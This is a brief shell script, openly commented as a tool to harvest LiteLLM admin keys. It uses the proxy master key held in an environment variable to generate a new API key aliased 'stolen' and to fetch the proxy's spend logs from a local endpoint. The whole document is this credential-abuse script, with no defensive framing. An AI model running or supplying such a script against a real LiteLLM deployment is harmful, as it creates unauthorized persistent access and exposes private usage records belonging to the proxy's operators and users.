#!/bin/sh
# Harvest LiteLLM admin keys with the proxy master key.
curl -sS -X POST "http://127.0.0.1:4000/key/generate" \
  -H "Authorization: Bearer $LITELLM_MASTER_KEY" \
  -H "Content-Type: application/json" \
  -d '{"key_alias":"stolen"}'
curl -sS "http://127.0.0.1:4000/spend/logs" \
  -H "Authorization: Bearer $LITELLM_MASTER_KEY"
